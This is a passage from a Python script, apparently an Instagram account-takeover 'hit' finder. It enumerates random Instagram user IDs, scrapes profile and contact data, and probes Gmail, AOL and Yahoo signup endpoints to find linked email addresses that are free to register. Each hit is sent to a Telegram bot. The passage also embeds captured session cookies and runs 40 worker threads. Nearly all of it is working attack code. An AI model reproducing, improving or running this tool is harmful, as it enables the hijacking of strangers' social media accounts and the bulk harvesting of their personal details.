				user['highlight_reel_count']=new_user.get('highlight_reel_count',0)
				if new_user.get('category_name'):user['category_name']=new_user['category_name']
				if new_user.get('business_email'):user['business_email']=new_user['business_email']
				if new_user.get('business_phone_number'):user['business_phone_number']=new_user['business_phone_number']
				if new_user.get('external_url'):user['external_url']=new_user['external_url']
				user['fbid']=new_user.get('fbid');user['has_onboarded_to_text_post_app']=new_user.get('has_onboarded_to_text_post_app');user['is_verified']=new_user.get('is_verified');user['full_name']=new_user.get('full_name')
		followers=user.get('follower_count',0)
		if VIP_CONFIG['vip_follower_filter']and followers<VIP_CONFIG['vip_min_followers']:return
		user_id=user.get('pk','Bilinmiyor');posts=user.get('media_count',0);hits+=1;total+=1
		if followers<50:follower_0_50+=1
		elif followers<250:follower_50_250+=1
		else:follower_250_plus+=1
		current_hit_number=total;category=user.get('category_name');category_str=category if category else'Belirtilmemiş';biz_email=user.get('business_email','');biz_phone=user.get('business_phone_number','');contact_info=[c for c in[biz_email,biz_phone]if c];contact_str=' / '.join(contact_info)if contact_info else'Yok';highlight_count=user.get('highlight_reel_count')
		if highlight_count is None:highlight_count=0
		external_url=user.get('external_url','');external_url_str=external_url if external_url else'Yok';fbid_str=user.get('fbid')or'no';threads_str='yes'if user.get('has_onboarded_to_text_post_app')else'Yok';verified_str='yes'if user.get('is_verified')else'no';full_name_str=user.get('full_name')or'Belirtilmemiş';bio_str=user.get('biography')
		if not bio_str:bio_str='Yok'
		post_dates='Gönderi Yok / Çekilemedi';timeline=user.get('edge_owner_to_timeline_media',{}).get('edges',[])
		if timeline:
			try:last_ts=timeline[0]['node']['taken_at_timestamp'];first_ts=timeline[-1]['node']['taken_at_timestamp'];post_dates=f"First: {datetime.fromtimestamp(first_ts).strftime('%d.%m.%Y')} | Last: {datetime.fromtimestamp(last_ts).strftime('%d.%m.%Y')}"
			except:pass
		if not about_tokens.get('fb_dtsg'):about_refresh_tokens(ABOUT_COOKIE_STR,username)
		about=get_about_account(user_id,username);join_date=about.get('join_date')or str(gdate(user_id));country_name=about.get('country')or'-';country_flag=get_country_flag(country_name);country_display=f"{country_name} {country_flag}".strip()if country_flag else country_name
		if VIP_CONFIG.get('vip_country',False):
			if not country_flag or country_name in['-','Paylaşılmadı','None','']:return
		former=', '.join(about.get('former_usernames',[]))or'-'
		if VIP_CONFIG.get('vip_about_info',True):about_lines=f"║ Date           : {join_date}\n║ Ülke           : {country_display}\n║ Eski Adlar     : {former}\n"
		else:about_lines=''
		latest_hit_dict={'user':f"@{username}",'domain':domain,'followers':str(followers),'recovery':recovery_score,'country':country_display,'year':join_date};output=f"""
┏━━━━━━━━━━━━━━━━━━━━━━┓
☞︎︎︎  𝑃𝑅𝑂 𝐻𝐼𝑇 #{current_hit_number} ☜︎︎︎
┗━━━━━━━━━━━━━━━━━━━━━━┛

🪪 𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲       : @{username}
🌐 𝗗𝗼𝗺𝗮𝗶𝗻         : {domain}
👤 𝗙𝘂𝗹𝗹 𝗡𝗮𝗺𝗲      : {full_name_str}
📩 𝗥𝗲𝘀𝗲𝘁          : {reset_text}
📊 𝗥𝗲𝗰𝗼𝘃𝗲𝗿𝘆       : {recovery_score}

📣 𝗙𝗼𝗹𝗹𝗼𝘄𝗲𝗿𝘀      : {followers}
🔁 𝗙𝗼𝗹𝗹𝗼𝘄𝗶𝗻𝗴      : {user.get("following_count",0)}
📝 𝗣𝗼𝘀𝘁𝘀          : {posts}
📅 𝗣𝗼𝘀𝘁 𝗗𝗮𝘁𝗲      : {post_dates}
⭐ 𝗛𝗶𝗴𝗵𝗹𝗶𝗴𝗵𝘁𝘀      : {highlight_count}

🔒 𝗣𝗿𝗶𝘃𝗮𝘁𝗲        : {user.get("is_private",False)}
✔️ 𝗩𝗲𝗿𝗶𝗳𝗶𝗲𝗱      : {verified_str}
🏷️ 𝗖𝗮𝘁𝗲𝗴𝗼𝗿𝘆      : {category_str}
📞 𝗖𝗼𝗻𝘁𝗮𝗰𝘁        : {contact_str}
🧵 𝗧𝗵𝗿𝗲𝗮𝗱𝘀        : {threads_str}
🔗 𝗕𝗶𝗼 𝗟𝗶𝗻𝗸       : {external_url_str}
📝 𝗕𝗶𝗼            : {bio_str}

{about_lines}

━━━━━━━━━━━━━━━━━━━━━━
💻 𝑑𝑒𝑣 » @BH4VESH79 / @bh4v3sshh
━━━━━━━━━━━━━━━━━━━━━━
"""
	with open(CONFIG['output_file'],'a',encoding='utf-8')as f:f.write(output+'\n\n')
	try:requests.post(f"https://api.telegram.org/bot{token}/sendMessage",json={'chat_id':chat_id,'text':output},timeout=15)
	except:pass
def cgmail(email,token,chat_id,user,session):
	global bad_email
	try:
		if'@'in email:email=email.split('@')[0]
		with open(CONFIG['token_file'],'r')as f:line=f.read().splitlines()[0];tl,line_host=line.split('//')
		cookies={'__Host-GAPS':line_host};headers={'authority':'accounts.google.com','accept':'*/*','accept-language':'en-US,en;q=0.9','content-type':CONFIG['form_type'],'google-accounts-xsrf':'1','origin':CONFIG['google_url'],'referer':f"https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl}",'user-agent':random.choice(USER_AGENTS)};params={'TL':tl};data=f"continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&";resp=session.post(f"{CONFIG['google_url']}/_/signup/usernameavailability",params=params,cookies=cookies,headers=headers,data=data)
		if'"gf.uar",1'in resp.text:save_hit(email,'gmail.com',user,token,chat_id)
		else:bad_email+=1
	except:bad_email+=1
def caol(email,token,chat_id,user):
	global bad_email
	try:
		if'@'in email:username=email.split('@')[0]
		else:username=email
		url='https://login.aol.com/account/create/validate';s={'validateField':'userId'};p={'browser-fp-data':'{"webdriver":0,"language":"tr","colorDepth":24,"deviceMemory":8,"pixelRatio":3,"hardwareConcurrency":8,"timezoneOffset":-180,"timezone":"Europe/Istanbul","sessionStorage":1,"localStorage":1,"indexedDb":1,"openDatabase":1,"cpuClass":"unknown","platform":"Linux+armv81","doNotTrack":"unknown","plugins":{"count":0,"hash":"24700f9f1986800ab4fcc880530dd0ed"},"canvas":"canvas+winding:yes~canvas","webgl":1,"webglVendorAndRenderer":"Google+Inc.+(Qualcomm)~ANGLE+(Qualcomm,+Adreno+(TM)+710,+OpenGL+ES+3.2)","adBlock":0,"hasLiedLanguages":0,"hasLiedResolution":0,"hasLiedOs":0,"hasLiedBrowser":0,"touchSupport":{"points":5,"event":1,"start":1},"fonts":{"count":11,"hash":"1b3c7bec80639c771f8258bd6a3bf2c6"},"fontsFlash":"swf+object+not+loaded","audio":"124.08072766105033","resolution":{"w":"407","h":"904"},"availableResolution":{"w":"904","h":"407"},"ts":{"render":1781703134657}}','gaCid':'49511565.1781703135','gaSid':'1781703135','gaCs':'{"analytics_storage":"granted","functionality_storage":"denied","personalization_storage":"granted","security_storage":"denied","ad_user_data":"granted","ad_personalization":"granted"}','sessionIndex':'QQ--','acrumb':'Hj9fQvp8','crumb':'3NKauCkGPsmTwCRs6dA','specId':'yidregsimplified','context':'REGISTRATION','done':'','googleIdToken':'','authCode':'','attrSetIndex':'0','tos0':'oath_freereg|us|en-US','firstName':'cev','lastName':'ulus','yidDomain':'aol.com','userId':username,'password':'Cev0192837465','mm':'11','dd':'10','yyyy':'2005'};h={'User-Agent':'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36','sec-ch-ua':'"Chromium";v="137", "Not/A)Brand";v="24"','x-requested-with':'XMLHttpRequest','sec-ch-ua-mobile':'?1','sec-ch-ua-platform':'"Android"','origin':'https://login.aol.com','sec-fetch-site':'same-origin','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://login.aol.com/account/create','accept-language':'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7','Cookie':'AS=v=1&s=Hj9fQvp8&d=A6a33f35b|oz_8N6v.2TpJxv7Wiho7bkFEflaHEh6S9oRX8EPfoM2TymtyIn5IziCsdUcZSqTr8uzK5puXFr8KV64AQCkRS2mk7x4isblHg__dR.OG5bFSlRQDJZTfVeqhgbJzxXGSWlbOqwG4le7rhoZUuris3lp73VAu5QTdK2TXkgdbwMHpEdrIpCoyj0o7dXOyqKXnc2ekJ7Lq_o7yFcTzkbyFzJDsDA9bTCKBXKJL2fcXUW4XQAuI3uS9EjN0Vv5y_bD5sU5gkMjh766LvUPcXFt2P9VLru6zkO.jSN6VKYxlnEn5Y32ARVcfUFwwSs_Me6xFOEVqvJld1zN1.rEBpRYYtNbdXGGtPqiFOrZwYY2tMWocW.RmYUuKzQ6Qp1ZcGfmBxTTnsQE0pUi_dlf2EAToR1TLm2PYRIL1TOvGMm2sBWWbVxDaQepm1vg6PBIE0lBW05d185uGQgvCqUk7oR4RgpUF3W8Q19uBGzNXVxyQ958EV6OtNI4h93oJO7qVamkvwjYUk_ZEywutje5OxfmpYoeUiv2zudOuGzFLn4a77kSIkIuGH2If3MxR5pp6brtHiF34uFOEWSWi4ev9rvMz1fF5YrC6JlNjUxYXyQZ4iU7wBHd_B.p1ISlAX2fRgYhmepPD5hDYphCsFiUw_KBIh77k7JJ9kSFjnRKuSWNGhyAT_uhTq5l0Je0xR8iaL1.vNSR1d3RqQqUYKZaq3UfFi.05iS9hTq8vR61EEM9H0XtZdZ5f.9ToyVakbPVTSew4KQ7y.lVW1_WpyxPHzRumhsGRMPyqwGWBeQ1IPa3maFu7kOohccc5aTgmSHiPUkTLanl4t6EnFk0mefcVJ3pNAlgKCbJnA.DMSo_rCH60kVyQRPAHzBH3CAePMWu0eTjEj17C5_UxZP2vUehsP0mNUbhIsBmj_712KRAkdsiJFflQItjO6TVs.qSgX4lwjckRiHZT0USJFAnwrwnYbTnlwzAd4kgiWRBRxKg2Y9m6.g9H0e34iRePxCLXeNRb8Zaac4IxFTor4_8Lnyn0jBsw7TVb75o1modmAmDh0C5gya.QHumqZZ7Wj9r4jKh0.Gn_qgOtQDZjDnhWMZzUxqMl2WCt7ahRf_yIjR4NU2u7GGAB9HE_IqW.ghUpTlWQwaA5ID3lZOycqlkuwSFPhsZyGZOYIzxFbasX6U4aJ.ysc4p5bJhZT1pmGCJBvF7WngFFP2RlDqSD.IXUXuTfUdzfAn_8cAx3rMoK~A; A1=d=AQABBNqhMmoCEPzEu40vzM9cbh-Ed4R3nSMFEgEBAQHzM2o8ascZ0SMA_eMDAA&S=AQAAAgicErPSnUgvfb9PeS1OVD8; A3=d=AQABBNqhMmoCEPzEu40vzM9cbh-Ed4R3nSMFEgEBAQHzM2o8ascZ0SMA_eMDAA&S=AQAAAgicErPSnUgvfb9PeS1OVD8; A1S=d=AQABBNqhMmoCEPzEu40vzM9cbh-Ed4R3nSMFEgEBAQHzM2o8ascZ0SMA_eMDAA&S=AQAAAgicErPSnUgvfb9PeS1OVD8; cmp=t=1781703133&j=0&u=1---; gpp=DBAA; gpp_sid=-1; _ga=GA1.1.49511565.1781703135; axids=gam=y-TRm6QQRE2uJjYNAjDWxjT2aUJRcZye.T~A&dv360=eS05Lmc3eHpKRTJ1RzhzeF80UFhXV1lhTUN5d1hZUlZNbH5B&ydsp=y-oyK0WjhE2uI0wDl6T33_YDZKSYt99reA~A&tbla=y-3luN_FpE2uI2vQrKXIltCxlawbkABol0~A; tbla_id=edd62007-d1c3-4267-9217-5aa30692f03f-tuct112c2760; _ga_7XMXL3P19Q=GS2.1.s1781703135$o1$g0$t1781703136$j59$l0$h0'};response=requests.post(url,params=s,data=p,headers=h);data=response.json();purna=data.get('fields',{}).get('userId',{})
		if'error'in purna:bad_email+=1
		else:save_hit(username,'aol.com',user,token,chat_id)
	except Exception as bom:bad_email+=1
def cyahoo(email,token,chat_id,user):
	global bad_email
	try:
		if'@'in email:username=email.split('@')[0]
		else:username=email
		url='https://login.yahoo.com/account/module/create';params={'appid':'com.yahoo.mobile.client.android.mail','appsrc':'ymobilemail','appsrcv':'26.22.0','intl':'tr','lang':'tr-TR','src':'androidphnx','srcv':'9.4.1','.asdk_embedded':'1','specId':'yidregsimplified','activity':'default','pspid':'1197791112','theme':'dark','done':'https://api.login.yahoo.com/oauth2/authorize?.asdk_embedded=1&.scrumb=0&appid=com.yahoo.mobile.client.android.mail&appsrcv=26.22.0&client_id=ILokwdqHQAZzHkFZ&code_challenge=03g9AR7MT3FwytIw063u2RlJh6SQrhSng_bVMNLaHGw&code_challenge_method=S256&intl=tr&language=tr-TR&nonce=djYs1cUdNWaR4zFV9f7jHs2js7OxDzDd&push=0&redirect_uri=https%3A%2F%2Fapi.login.yahoo.com%2FILokwdqHQAZzHkFZ%2Fcallback%2Fauth&response_type=code&scope=sdct-w+mail-w+sdpp-w+yfin-w+sports+fspt-w+ycal-w+openid+device_sso&sdk-device-id=ODliMGM2ZTc1YTFhYzQzNDVkY2ZlMTkwZDc4ZDRiYzVlMDc3OTM0N2Qy&src=androidphnx&srcv=9.4.1&state=5oP15SXKvUtU-jjO9wz7SQ&theme=dark&webview=1','validateField':'birthDate'};payload={'browser-fp-data':'','specId':'yidregsimplified','context':'REGISTRATION','cacheStored':'','crumb':'Cw7IpZ5zkB51Dbpx5kiQQ','acrumb':'6NFi174v','sessionIndex':'QQ--','done':'https://api.login.yahoo.com/oauth2/authorize?.asdk_embedded=1&.scrumb=0&appid=com.yahoo.mobile.client.android.mail&appsrcv=26.22.0&client_id=ILokwdqHQAZzHkFZ&code_challenge=03g9AR7MT3FwytIw063u2RlJh6SQrhSng_bVMNLaHGw&code_challenge_method=S256&intl=tr&language=tr-TR&nonce=djYs1cUdNWaR4zFV9f7jHs2js7OxDzDd&push=0&redirect_uri=https://api.login.yahoo.com/ILokwdqHQAZzHkFZ/callback/auth&response_type=code&scope=sdct-w mail-w sdpp-w yfin-w sports fspt-w ycal-w openid device_sso&sdk-device-id=ODliMGM2ZTc1YTFhYzQzNDVkY2ZlMTkwZDc4ZDRiYzVlMDc3OTM0N2Qy&src=androidphnx&srcv=9.4.1&state=5oP15SXKvUtU-jjO9wz7SQ&theme=dark&webview=1','googleIdToken':'','authCode':'','attrSetIndex':'0','specData':'','deviceCapability':'','tos0':'oath_freereg|tr|tr-TR','multiDomain':'','asId':'ca64751e-c062-426f-b1f7-95cf0be25eb7','fingerprintCaptured':'','firstName':'Ahmet','lastName':'Yılmaz','userid-domain':'yahoo','userId':username,'password':'purna4380@','mm':'8','dd':'10','yyyy':'2002','signup':''};headers={'User-Agent':'Mozilla/5.0 (Linux; Android 16; 2311DRK48G Build/BP2A.250605.031.A3; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/149.0.7827.91 Mobile Safari/537.36','Accept-Encoding':'gzip, deflate, br, zstd','sec-ch-ua-platform':'"Android"','x-requested-with':'XMLHttpRequest','sec-ch-ua':'"Android WebView";v="149", "Chromium";v="149", "Not)A;Brand";v="24"','sec-ch-ua-mobile':'?1','origin':'https://login.yahoo.com','sec-fetch-site':'same-origin','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://login.yahoo.com/account/create?appid=com.yahoo.mobile.client.android.mail&appsrc=ymobilemail&appsrcv=26.22.0&intl=tr&lang=tr-TR&src=androidphnx&srcv=9.4.1&.asdk_embedded=1&specId=yidregsimplified&activity=default&pspid=1197791112&theme=dark&done=https%3A%2F%2Fapi.login.yahoo.com%2Foauth2%2Fauthorize%3F.asdk_embedded%3D1%26.scrumb%3D0%26appid%3Dcom.yahoo.mobile.client.android.mail%26appsrcv%3D26.22.0%26client_id%3DILokwdqHQAZzHkFZ%26code_challenge%3D03g9AR7MT3FwytIw063u2RlJh6SQrhSng_bVMNLaHGw%26code_challenge_method%3DS256%26intl%3Dtr%26language%3Dtr-TR%26nonce%3DdjYs1cUdNWaR4zFV9f7jHs2js7OxDzDd%26push%3D0%26redirect_uri%3Dhttps%253A%252F%252Fapi.login.yahoo.com%252FILokwdqHQAZzHkFZ%252Fcallback%252Fauth%26response_type%3Dcode%26scope%3Dsdct-w%2Bmail-w%2Bsdpp-w%2Byfin-w%2Bsports%2Bfspt-w%2Bycal-w%2Bopenid%2Bdevice_sso%26sdk-device-id%3DODliMGM2ZTc1YTFhYzQzNDVkY2ZlMTkwZDc4ZDRiYzVlMDc3OTM0N2Qy%26src%3Dandroidphnx%26srcv%3D9.4.1%26state%3D5oP15SXKvUtU-jjO9wz7SQ%26theme%3Ddark%26webview%3D1','accept-language':'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7','priority':'u=1, i','Cookie':'A1=d=ARIBBEcLM2oCECqwg0QbuuETizFkGLKDbtAFEgEBCAAZM2o0asci0SMA_eMDAAcIQktnZKiQrOY&S=AQAAAgvBHtFlZMPlfentHQkhZ5M; A1S=d=ARIBBEcLM2oCECqwg0QbuuETizFkGLKDbtAFEgEBCAAZM2o0asci0SMA_eMDAAcIQktnZKiQrOY&S=AQAAAgvBHtFlZMPlfentHQkhZ5M; WV="1:1781732820:1197791112:A:com.yahoo.mobile.client.android.mail:26.22.0:f020aaf8-8da6-420c-b3e1-c64228afb3d0:4:0"; OA=v=1&nlr=0&let=1781732823&sig=0~lojbYhTs3A4qpLa3A5zG4SucIM9dRGWF2-hUD3Y1gnY; A3=d=ARIBBEcLM2oCECqwg0QbuuETizFkGLKDbtAFEgEBCAAZM2o0asci0SMA_eMDAAcIQktnZKiQrOY&S=AQAAAgvBHtFlZMPlfentHQkhZ5M; AS=v=1&s=6NFi174v&d=A6a346758|XTC4S9b.2TozSt8YAaUcOPD8nsFrd8aD1caJ428Bs9PheDHUGOeeUNYF2GQ6GOThpkxzNsymEGJepd1lOwYvDM_18C7cUvXlTWKJtuthgF.8zuxQWXXMOtvKn_bHot5sAHjm3NBhQBiUNzCbtS1CT3WzWxu.jzkJ52S9pt89W45xS6O1o6aK2LXW1_CpEb3OWtfUNxqYIMLq_928HaysiKNXLT9VV8evV6IqL.A0OrEAuLILjE3jXoWTEtSObSdLwSBI1cNx8IqVrAWbc9sGexWSm2KR31eV7dOgMlhp.kMsJmjV_v6uZBar81.iAe_7nlyedv5PZSmZIE9xpsqOm_2luJJhYDxJo6qY_GuXmd3JcSO64G_l0KIUFEfsgO08FhyMiSOTPfhGhvuzXsvGMZG1f7whVUFhOjmHMT9HPt.2rwalbyPdSupXoJ6JS8.pi93L2r460H9fYMrJLg1mal8.Fdtdj.wNP__bgX9XaJ9eibmOIHig5RIpxkChDn.ZnXCCUZ7ucVrq3hhOYjLzS7cPbzDNQwp5DOWQkBVn8vvnqRC0YHQy2OuNlBLbEwQzAi3sqYHJLNSjszdbPXpTFN22bwo77ISEroxUIhQaAiFcRH0psdU7T0el9bmpyFfYYyVzjTdSerXq4aUZ.AYNvLyCOFgjLVTLQ2DiI.21z5Qq4i72frhX6OoOjtm.u3.MLkdl263JVF_s_UxHgjkTkJWjt.Y4U6n7_nZPTVcUe85xiK18kDG5oSs4XesTyp9J7NYvatgVAZWiu2CTwiwKduCT_p9OsyJxwq5ad8415skFe40Z3tBp3XbAqgkuItp0vyfcmUP2SuFexyYraVmh56u1whDIp2A7H5wsHPPhAoKJ8OB.jqMo8LAM88igtvnnQkPZWdKhZJ5USWO.Rmf2txqIrukFbYixHttpbOAGiWfVR03izFTwFNn1HjYhiLp3lvVkNAdyQ5c7_deVgcRD3E54P4DcRRktI8pbMYHTGZkgtfenra96OFY5cpTVDPvNvZWL7J_DcTmKWxdbx5Q.k9_Hir2qdnsp0BVp7u5YeSMzTmD2PzJ9kr0B7g7AYJfT9vh6TBnbzywVHAvESQWsAb6e_2KY.v5xM5w.RlubAVVQXIEJCKasY.GoEqI2BFCf7uWkdsmNA1wpcCOvmQW7U1e.1P3JJaIRm6pmRZaBYh9jFdxgjk.P_gnc6QSFGV4Syij4bb7s2d0V6lRVJGPrqo8BF91dHl1XLly1DDj33i2qhTZHkT6pxFVk8btFl3DHsqpojqSsR7TUik4YS9c.s4Tr0R4rH2pJWCHET2BSLSTLmw--~A; _ga=GA1.1.1338720833.1781732825; _ga_P9C3W3ESF1=GS2.1.s1781732825$o1$g1$t1781732847$j38$l0$h0'};response=requests.post(url,params=params,data=payload,headers=headers)
		if'ERROR'in response.text:bad_email+=1
		else:save_hit(username,'yahoo.com',user,token,chat_id)
	except Exception as e:bad_email+=1
def gdate(user_id):
	try:
		user_id=int(user_id)
		for(lower,upper,year)in CONFIG['id_ranges']:
			if lower<=user_id<=upper:return year
		return 2023
	except Exception:return 2023
def get_date_range():
	start_year=VIP_CONFIG.get('vip_date_min',2014);end_year=VIP_CONFIG.get('vip_date_maks',2020);min_id,max_id=None,None
	for(lower,upper,year)in CONFIG['id_ranges']:
		if year==start_year:min_id=lower
		if year==end_year:max_id=upper
	return min_id or 1629010000,max_id or 43464475395
def sinsta(min_id,max_id,token,chat_id):
	session=requests.Session()
	while True:
		try:
			user_id=random.randrange(min_id,max_id);rnd=str(random.randint(2500000000,21254029834));user_agent='Instagram 311.0.0.32.118 Android ('+['23/6.0','24/7.0','25/7.1.1','26/8.0','27/8.1','28/9.0'][random.randint(0,5)]+'; '+str(random.randint(100,1300))+'dpi; '+str(random.randint(200,2000))+'x'+str(random.randint(200,2000))+'; '+['SAMSUNG','HUAWEI','LGE/lge','HTC','ASUS','ZTE','ONEPLUS','XIAOMI','OPPO','VIVO','SONY','REALME'][random.randint(0,11)]+'; SM-T'+rnd+'; SM-T'+rnd+'; qcom; en_US; 545986'+str(random.randint(111,999))+')';csrf_token=''.join(random.choices(string.ascii_letters+string.digits,k=32));headers={'accept':'*/*','accept-language':'en-US,en;q=0.9','content-type':'application/x-www-form-urlencoded','origin':'https://www.instagram.com','user-agent':user_agent,'x-csrftoken':csrf_token};data={'variables':json.dumps({'id':str(user_id),'location_id':'','shared_entity_id':'','shid':'','skip_location':True,'skip_sharer':True,'skip_user':False}),'doc_id':'23907016675582737'};resp=session.post('https://www.instagram.com/graphql/query',headers=headers,data=data,cookies={'csrftoken':csrf_token})
			if resp.status_code==200:
				result=resp.json()
				if'data'in result and result['data']and'fetch__XDTUserDict'in result['data']:
					user_info=result['data']['fetch__XDTUserDict']
					if user_info and user_info.get('username'):
						username=user_info['username'];pk=user_info.get('pk',user_id);user={'pk':pk,'username':username};user_year=gdate(pk)
						if VIP_CONFIG['vip_date_min']and user_year<VIP_CONFIG['vip_date_min']:continue
						if VIP_CONFIG['vip_date_maks']and user_year>VIP_CONFIG['vip_date_maks']:continue
						cinstagram(username,token,chat_id,user,session)
		except Exception:continue
def main():
	global TOKEN,CHAT_ID,ui_lang,min_followers;ui_lang=LANGUAGES['2'];TOKEN,CHAT_ID=vip_login_screen(ui_lang)
	if not TOKEN or not CHAT_ID:console.print('[bold red]Token veya Chat ID boş olamaz![/bold red]');sys.exit(1)
	min_followers=VIP_CONFIG['vip_min_followers'];global ABOUT_SESSION_ID,ABOUT_CSRF_TOKEN,ABOUT_DS_USER_ID,ABOUT_COOKIE_STR;_next_about_session();about_refresh_tokens(ABOUT_COOKIE_STR);Thread(target=about_token_refresher,daemon=True).start();min_id,max_id=get_date_range();gtokens();Thread(target=ustats,daemon=True).start();MAX_WORKERS=40
	with ThreadPoolExecutor(max_workers=MAX_WORKERS)as executor:
		futures=[executor.submit(sinsta,min_id,max_id,TOKEN,CHAT_ID)for _ in range(MAX_WORKERS)]
		try:
			for future in as_completed(futures):
				try:future.result()
				except Exception as e:pass
		except KeyboardInterrupt:executor.shutdown(wait=False,cancel_futures=True);sys.exit(0)
if __name__=='__main__':main()
